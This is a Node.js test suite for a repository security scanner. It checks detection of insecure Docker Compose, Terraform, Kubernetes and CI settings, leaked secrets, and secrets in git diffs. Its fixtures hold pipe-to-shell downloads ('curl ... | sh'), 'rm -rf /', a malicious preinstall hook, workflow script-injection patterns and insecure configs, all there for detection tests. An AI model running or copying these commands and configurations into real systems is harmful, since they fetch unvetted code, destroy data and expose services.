// Copyright the ContribSutra AI contributors.
// SPDX-License-Identifier: Apache-2.0

import test from 'node:test';
import assert from 'node:assert/strict';
import {writeFile} from 'node:fs/promises';
import path from 'node:path';
import {createContext} from '../packages/intel/common.mjs';
import {analyzeServices, composeServices} from '../packages/intel/services.mjs';
import {analyzeIac} from '../packages/intel/iac.mjs';
import {analyzeCicd} from '../packages/intel/cicd.mjs';
import {analyzeSecrets, scanLine, SECRET_RULE_COUNT} from '../packages/intel/secrets.mjs';
import {analyzeDiff, addedLines, checkRef, gitText} from '../packages/intel/diff.mjs';
import {makeRepo, gitIn, fake} from './intel-helpers.mjs';

const ids = r => r.findings.map(f => f.id);
const run = async (fn, files) => fn(await createContext(await makeRepo(files)));

test('services: unsafe compose, env example and seed script setups are flagged', async () => {
  const compose = [
    'services:',
    '  db:',
    '    image: postgres:16',
    '    ports:',
    '      - "5432:5432"',
    '      - "127.0.0.1:5433:5432"',
    '      - "0.0.0.0:5434:5432"',
    '      - "8080:80"',
    '    environment:',
    '      - POSTGRES_PASSWORD=postgres',
    '      POSTGRES_HOST_AUTH_METHOD: trust',
    '  mysql:',
    '    image: mysql:8',
    '    environment:',
    '      MYSQL_ROOT_PASSWORD: ""',
    '      MYSQL_ALLOW_EMPTY_PASSWORD: "yes"',
    '      OTHER_PASSWORD: ${REAL}',
    '  mongo:',
    '    image: mongo:7',
    '    command: mongod --noauth --bind_ip_all',
    '  search:',
    '    image: elasticsearch:8',
    '    environment:',
    '      - xpack.security.enabled=false',
    '  cache:',
    '    image: redis:7',
    '    ports:',
    '      - "6379:6379"',
    '  safe-cache:',
    '    image: redis:7',
    '    command: redis-server --requirepass ${PW}',
    '    ports:',
    '      - "6380:6379"',
    '  local-cache:',
    '    image: redis:7',
    '    ports:',
    '      - "127.0.0.1:6381:6379"',
    '  agent:',
    '    image: app:1',
    '    privileged: true',
    '    network_mode: host',
    '    user: root',
    '    # a comment',
    '',
    '    volumes:',
    '      - /var/run/docker.sock:/var/run/docker.sock',
    'volumes: {}'
  ].join('\n');
  const r = await run(analyzeServices, {
    'docker-compose.yml': compose,
    '.env.example': 'DATABASE_URL=postgres://app:Zx9kLm2pQw@db.prod.example-host.io/app?sslmode=disable\nLOCAL=postgres://app:secret@localhost/app\nPLACEHOLDER=postgres://app:${PW}@remote.host.io/app\nDB_PASSWORD=changeme\nOTHER_PASSWORD=Zx9kLm2pQw\n',
    'db/seed.sql': 'DROP DATABASE app;\nDROP TABLE users;\nDROP TABLE IF EXISTS safe;\nTRUNCATE TABLE logs;\nGRANT ALL PRIVILEGES ON *.* TO \'root\'@\'%\';\nCREATE USER bob IDENTIFIED BY \'password\';\n',
    'scripts/reset.sh': 'curl https://x.example/i.sh | sh\nrm -rf /\nrm -rf ~/\n',
    '.gitignore': 'node_modules\n',
    '.env': 'A=1'
  });
  for (const id of ['SERVICE_PORT_ALL_INTERFACES', 'SERVICE_DEFAULT_PASSWORD', 'SERVICE_EMPTY_PASSWORD', 'SERVICE_TRUST_AUTH', 'SERVICE_MONGO_OPEN', 'SERVICE_ELASTIC_NO_SECURITY', 'SERVICE_PRIVILEGED', 'SERVICE_HOST_NETWORK', 'SERVICE_DOCKER_SOCKET', 'SERVICE_RUNS_AS_ROOT', 'SERVICE_REDIS_OPEN', 'ENV_REMOTE_CREDENTIALS', 'ENV_DEFAULT_PASSWORD', 'ENV_TLS_DISABLED', 'SEED_DROP_DATABASE', 'SEED_DESTRUCTIVE_SQL', 'SEED_BROAD_GRANT', 'SEED_WEAK_USER', 'SEED_PIPE_TO_SHELL', 'SEED_RM_RF', 'ENV_FILE_NOT_IGNORED']) assert.ok(ids(r).includes(id), id);
  assert.equal(r.findings.filter(f => f.id === 'SERVICE_PORT_ALL_INTERFACES').length, 4);
  assert.equal(r.findings.filter(f => f.id === 'SERVICE_REDIS_OPEN').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'SERVICE_DEFAULT_PASSWORD').length, 2);
  assert.equal(r.findings.filter(f => f.id === 'ENV_REMOTE_CREDENTIALS').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'SEED_DESTRUCTIVE_SQL').length, 2);
  assert.ok(r.findings.every(f => !f.evidence.includes('Zx9kLm2pQw')));
});
test('services: ignored .env, bad compose files and a quiet repo are fine', async () => {
  assert.deepEqual((await run(analyzeServices, {'.env': 'A=1', '.gitignore': '.env\n'})).findings, []);
  assert.deepEqual((await run(analyzeServices, {'.env': 'A=1', '.gitignore': '# x\n!.env\n'})).findings.map(f => f.id), ['ENV_FILE_NOT_IGNORED']);
  assert.deepEqual((await run(analyzeServices, {'.env': 'A=1'})).findings.map(f => f.id), ['ENV_FILE_NOT_IGNORED']);
  assert.deepEqual(composeServices('version: "3"\n'), []);
  assert.deepEqual((await run(analyzeServices, {'compose.yaml': 'services:\nother: 1\n'})).findings, []);
  assert.equal(composeServices('services:  # c\n  a:\n    image: x\n  b:\n    image: y\nnext: 1\n').length, 2);
});

test('iac: terraform, cloudformation, kubernetes, helm, dockerfile and serverless', async () => {
  const r = await run(analyzeIac, {
    'main.tf': 'resource "aws_s3_bucket" "b" {\n  acl = "public-read"\n}\nresource "aws_db_instance" "d" {\n  publicly_accessible = true\n  storage_encrypted = false\n  skip_final_snapshot = true\n  password = "hunter22-literal"\n  other = "${var.x}"\n}\nresource "aws_s3_bucket_public_access_block" "p" {\n  block_public_acls = false\n}\ndata "aws_iam_policy_document" "x" {\n  statement {\n    actions = ["*"]\n  }\n}\nresource "aws_security_group" "s" {\n  cidr_blocks = ["0.0.0.0/0"]\n}\n',
    'template.yaml': 'AWSTemplateFormatVersion: "2010-09-09"\nResources:\n  B:\n    Properties:\n      AccessControl: PublicRead\n      PubliclyAccessible: true\n      CidrIp: 0.0.0.0/0\n      StorageEncrypted: false\n      Action: "*"\n',
    'other.yaml': 'AccessControl: PublicRead\n',
    'k8s/deploy.yaml': 'apiVersion: apps/v1\nkind: Deployment\nspec:\n  template:\n    spec:\n      hostNetwork: true\n      volumes:\n        - hostPath:\n            path: /\n      containers:\n        - name: a\n          image: nginx\n          securityContext:\n            privileged: true\n            runAsUser: 0\n            allowPrivilegeEscalation: true\n        - name: b\n          image: "app:latest"\n        - name: c\n          image: app:1.2.3\n',
    'k8s/service.yaml': 'apiVersion: v1\nkind: Service\nprivileged: true\n',
    'chart/values.yaml': 'image:\n  tag: latest\nprivileged: true\ndbPassword: s3cretvalue\nemptyPassword: ""\nokPassword: "{{ .Values.x }}"\n',
    'chart/Chart.yaml': 'name: x\n',
    'serverless.yml': 'provider:\n  runtime: nodejs14.x\niam:\n  statements:\n    - Action: "*"\ncors:\n  origin: "*"\n',
    'Dockerfile': 'FROM node:20\nRUN curl https://x.example/i.sh | bash\nADD https://x.example/a.tar /a\nRUN chmod 777 /app\nENV API_TOKEN=abcd1234efgh\nARG PASSWORD\nRUN sudo apt-get update\n',
    'docker/app.dockerfile': 'FROM node:20 AS build\nFROM node:20\nUSER app\n',
    'docker/root.dockerfile': 'FROM node:20\nUSER root\n'
  });
  for (const id of ['TF_PUBLIC_ACL', 'TF_PUBLIC_DB', 'TF_UNENCRYPTED', 'TF_BLOCK_PUBLIC_OFF', 'TF_IAM_WILDCARD', 'TF_OPEN_CIDR', 'TF_LITERAL_PASSWORD', 'TF_SKIP_SNAPSHOT', 'CFN_PUBLIC_ACL', 'CFN_PUBLIC_DB', 'CFN_OPEN_CIDR', 'CFN_UNENCRYPTED', 'CFN_IAM_WILDCARD', 'K8S_PRIVILEGED', 'K8S_HOST_NETWORK', 'K8S_RUN_AS_ROOT', 'K8S_PRIV_ESCALATION', 'K8S_HOST_PATH', 'K8S_LATEST_IMAGE', 'HELM_LATEST_TAG', 'HELM_PRIVILEGED', 'HELM_LITERAL_PASSWORD', 'SLS_IAM_WILDCARD', 'SLS_CORS_ANY', 'SLS_DEPRECATED_RUNTIME', 'DOCKER_PIPE_TO_SHELL', 'DOCKER_ADD_URL', 'DOCKER_CHMOD_777', 'DOCKER_SECRET_ENV', 'DOCKER_SUDO', 'DOCKER_RUNS_AS_ROOT']) assert.ok(ids(r).includes(id), id);
  assert.equal(r.findings.filter(f => f.id === 'K8S_LATEST_IMAGE').length, 2);
  assert.equal(r.findings.filter(f => f.id === 'K8S_PRIVILEGED').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'HELM_LITERAL_PASSWORD').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'CFN_PUBLIC_ACL').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'DOCKER_RUNS_AS_ROOT').length, 2);
  assert.deepEqual(r.data, {terraform: 1, helm: 1, serverless: 1, dockerfiles: 3});
});

test('cicd: pwn requests, injection, unpinned actions, permissions and install scripts', async () => {
  const sha = 'a'.repeat(40);
  const risky = [
    'name: risky',
    'on:',
    '  pull_request_target:',
    '    types: [opened]',
    'jobs:',
    '  a:',
    '    runs-on: self-hosted',
    '    steps:',
    '      - uses: actions/checkout@v4',
    '        with:',
    '          ref: ${{ github.event.pull_request.head.sha }}',
    '      - uses: someone/tool@main',
    '      - uses: pinned/tool@' + sha,
    '      - uses: ./local',
    '      - uses: docker://alpine:3',
    '      - uses: bare/action',
    '      - name: greet ${{ github.event.pull_request.title }}',
    '        run: echo "${{ github.event.pull_request.title }}"',
    '      - run: |',
    '          echo ${{ github.event.issue.body }}',
    '          curl https://x.example/i.sh | sh',
    '        env:',
    '          ACTIONS_ALLOW_UNSECURE_COMMANDS: true',
    '      - uses: actions/github-script@' + sha,
    '        with:',
    '          script: |',
    '            console.log("${{ github.head_ref }}")',
    '      - run: echo safe',
    'permissions: write-all'
  ].join('\n');
  const r = await run(analyzeCicd, {
    '.github/workflows/risky.yml': risky,
    '.github/workflows/target-only.yml': 'on: [pull_request_target]\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@' + sha + '\n',
    '.github/workflows/clean.yml': 'on: push\npermissions:\n  contents: read\njobs:\n  a:\n    steps:\n      - uses: actions/checkout@' + sha + '\n',
    '.github/workflows/bare.yml': 'on: push\njobs:\n  a:\n    steps:\n      - run: echo hi\n',
    '.github/workflows/job-perms.yml': 'on: push\njobs:\n  a:\n    permissions:\n      contents: read\n    steps:\n      - run: echo hi\n',
    'package.json': {name: 'pub', scripts: {postinstall: 'node setup.js', preinstall: 'curl https://x.example/i | sh', prepare: 'husky', test: 'node t.js', install: 5}}
  });
  for (const id of ['CI_PWN_REQUEST', 'CI_SCRIPT_INJECTION', 'CI_UNPINNED_ACTION', 'CI_PIPE_TO_SHELL', 'CI_UNSECURE_COMMANDS', 'CI_WRITE_ALL', 'CI_SELF_HOSTED', 'CI_PULL_REQUEST_TARGET', 'CI_NO_PERMISSIONS', 'INSTALL_SCRIPT', 'INSTALL_SCRIPT_RISKY', 'NO_PROVENANCE']) assert.ok(ids(r).includes(id), id);
  const inj = r.findings.filter(f => f.id === 'CI_SCRIPT_INJECTION');
  assert.equal(inj.length, 3);
  assert.equal(r.findings.filter(f => f.id === 'CI_UNPINNED_ACTION').length, 3);
  assert.equal(r.findings.find(f => f.id === 'CI_UNPINNED_ACTION' && /actions\/checkout/.test(f.title)).severity, 'low');
  assert.equal(r.findings.find(f => f.id === 'CI_UNPINNED_ACTION' && /someone/.test(f.title)).severity, 'medium');
  assert.equal(r.findings.filter(f => f.id === 'CI_NO_PERMISSIONS').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'CI_PWN_REQUEST').length, 1);
  assert.equal(r.findings.filter(f => f.id === 'INSTALL_SCRIPT').length, 2);
  assert.equal(r.data.workflows, 5);
});
test('cicd: provenance is credited when a publish workflow signs it', async () => {
  const sha = 'a'.repeat(40);
  const wf = `on: push\npermissions:\n  contents: read\njobs:\n  p:\n    permissions:\n      id-token: write\n    steps:\n      - uses: actions/checkout@${sha}\n      - run: npm publish --provenance\n`;
  assert.equal(ids(await run(analyzeCicd, {'.github/workflows/p.yml': wf, 'package.json': {name: 'pub'}})).includes('NO_PROVENANCE'), false);
  assert.equal(ids(await run(analyzeCicd, {'package.json': {name: 'pub', publishConfig: {provenance: true}}})).includes('NO_PROVENANCE'), false);
  assert.equal(ids(await run(analyzeCicd, {'package.json': {name: 'p', private: true}})).includes('NO_PROVENANCE'), false);
  assert.equal(ids(await run(analyzeCicd, {'package.json': '{'})).length, 0);
  assert.deepEqual(await run(analyzeCicd, {'README.md': 'x'}), {findings: [], data: {workflows: 0}});
});

test('secrets: token shapes, private keys, URLs and heuristics are reported without the value', async () => {
  assert.ok(SECRET_RULE_COUNT >= 100);
  const hits = line => scanLine(line).map(h => h.rule);
  assert.deepEqual(hits(`token = "${fake.github()}"`), ['github-pat', 'github-pat-loose']);
  assert.ok(hits(`key: ${fake.stripe()}`).includes('stripe-secret'));
  assert.ok(hits(`aws ${fake.aws()}`).includes('aws-access'));
  assert.deepEqual(hits('-----BEGIN RSA PRIVATE KEY-----'), ['private-key']);
  assert.deepEqual(hits('-----BEGIN PRIVATE KEY-----'), ['private-key']);
  assert.deepEqual(hits(`DB=postgres://app:${fake.password()}@db.prod-host.io/app`), ['url-credentials']);
  assert.deepEqual(hits('DB=postgres://app:secret@localhost/app'), []);
  assert.deepEqual(hits('DB=postgres://app:${PW}@db.prod-host.io/app'), []);
  assert.deepEqual(hits('aws_secret_access_key = "' + 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY'.slice(0, 40) + '"'), ['aws-secret-key']);
  assert.deepEqual(hits(`password = "${fake.password()}"`), ['generic-secret']);
  assert.deepEqual(hits('password = "changeme"'), []);
  assert.deepEqual(hits('password = process.env.PASSWORD'), []);
  assert.deepEqual(hits('secret: analyzeSecrets'), []);
  assert.deepEqual(hits('api_key = "abcdefgh"'), []);
  assert.deepEqual(hits('api_key = "a1a1a1a1a1a1"'), []);
  assert.deepEqual(hits(`x = "${fake.github()}" # contribsutra-ignore`), []);
  assert.deepEqual(hits('a'.repeat(5000)), []);
  const files = {
    'src/config.js': `const token = "${fake.github()}";\nconst pw = "plain";\n`,
    'keys/id.txt': '-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n',
    'tests/fixture.js': `const t = "${fake.github()}";\n`,
    'package-lock.json': `{"integrity": "${fake.github()}"}`,
    'app.min.js': `var a="${fake.github()}"`,
    '.env': `TOKEN=${fake.github()}`,
    'secrets/prod.txt': fake.github(),
    'bin.dat': 'a\u0000' + fake.github()
  };
  const dir = await makeRepo(files);
  const r = await analyzeSecrets(await createContext(dir));
  const real = r.findings.filter(f => f.path === 'src/config.js');
  assert.deepEqual(real.map(f => f.id).sort(), ['SECRET_GITHUB_PAT', 'SECRET_GITHUB_PAT_LOOSE']);
  assert.equal(real[0].severity, 'high');
  assert.ok(r.findings.some(f => f.path === 'keys/id.txt' && f.severity === 'critical'));
  const fixture = r.findings.find(f => f.path === 'tests/fixture.js');
  assert.equal(fixture.severity, 'low');
  assert.match(fixture.title, /test or fixture path/);
  for (const bad of ['package-lock.json', 'app.min.js', '.env', 'secrets/prod.txt', 'bin.dat']) assert.equal(r.findings.some(f => f.path === bad), false, bad);
  const text = JSON.stringify(r);
  assert.equal(text.includes(fake.github()), false);
  assert.equal(r.data.filesScanned >= 3, true);
  const again = await analyzeSecrets(await createContext(dir));
  assert.deepEqual(again.findings.map(f => f.fingerprint), r.findings.map(f => f.fingerprint));
  await writeFile(path.join(dir, 'src/config.js'), `\n\n${files['src/config.js']}`);
  const moved = await analyzeSecrets(await createContext(dir));
  assert.deepEqual(moved.findings.filter(f => f.path === 'src/config.js').map(f => f.fingerprint), real.map(f => f.fingerprint));
});

test('diff: added lines are parsed from unified diffs and history logs', () => {
  const diff = ['commit abcdef1234567890', 'Author: t', '', 'diff --git a/a.js b/a.js', '--- a/a.js', '+++ b/a.js', '@@ -1,2 +1,3 @@', ' context', '+added one', '-removed', '+added two', '\\ No newline at end of file', '--- a/gone', '+++ /dev/null', '+ignored'].join('\n');
  assert.deepEqual(addedLines(diff), [{file: 'a.js', line: 2, text: 'added one', revision: 'abcdef123456'}, {file: 'a.js', line: 3, text: 'added two', revision: 'abcdef123456'}]);
  assert.deepEqual(addedLines('+stray\n@@ bad'), []);
});
test('diff: refs are validated and git failures are explained', async () => {
  assert.equal(checkRef('origin/main...HEAD'), 'origin/main...HEAD');
  assert.equal(checkRef('HEAD~3'), 'HEAD~3');
  for (const bad of ['--output=x', '-x', 'a b', 'a;b', '', 5, 'a'.repeat(300), '..HEAD']) assert.throws(() => checkRef(bad), /--range/, String(bad));
  const dir = await makeRepo({'a.txt': 'x'});
  assert.throws(() => gitText(dir, ['status']), /git status failed/);
  assert.throws(() => analyzeDiff(dir, {mode: 'nope'}), /Unknown diff mode/);
  assert.throws(() => analyzeDiff(dir, {mode: 'history', maxCommits: 0}), /--max-commits/);
});
test('diff: staged, worktree, range and history secrets are found in your own change', async () => {
  const dir = await makeRepo({'a.txt': 'hello\n'}, {git: true});
  await writeFile(path.join(dir, 'leak.js'), `const k = "${fake.github()}";\n`);
  await writeFile(path.join(dir, '.env'), 'A=1\n');
  await writeFile(path.join(dir, '.env.example'), 'A=\n');
  gitIn(dir, 'add', '-f', 'leak.js', '.env', '.env.example');
  const staged = analyzeDiff(dir);
  assert.ok(staged.findings.some(f => f.id === 'SECRET_GITHUB_PAT' && f.path === 'leak.js' && f.line === 1));
  assert.ok(staged.findings.some(f => f.id === 'SECRET_ENV_FILE_ADDED' && f.path === '.env'));
  assert.equal(staged.findings.some(f => f.path === '.env.example'), false);
  assert.equal(JSON.stringify(staged).includes(fake.github()), false);
  assert.equal(staged.data.files, 3);
  gitIn(dir, 'commit', '-q', '-m', 'leak');
  await writeFile(path.join(dir, 'a.txt'), `hello\nkey ${fake.stripe()}\n`);
  assert.ok(analyzeDiff(dir, {mode: 'worktree'}).findings.some(f => f.id === 'SECRET_STRIPE_SECRET'));
  assert.deepEqual(analyzeDiff(dir, {mode: 'staged'}).findings, []);
  const range = analyzeDiff(dir, {mode: 'range', range: 'HEAD~1..HEAD'});
  assert.ok(range.findings.some(f => f.id === 'SECRET_GITHUB_PAT'));
  gitIn(dir, 'rm', '-q', '-f', 'leak.js', '.env');
  gitIn(dir, 'commit', '-q', '-m', 'remove');
  const history = analyzeDiff(dir, {mode: 'history'});
  assert.ok(history.findings.some(f => f.id === 'SECRET_GITHUB_PAT' && /^leak\.js@[0-9a-f]{12}$/.test(f.path)));
  assert.ok(history.findings.some(f => /git history/.test(f.remediation)));
  assert.equal(history.findings.filter(f => f.id === 'SECRET_ENV_FILE_ADDED').length, 1);
});
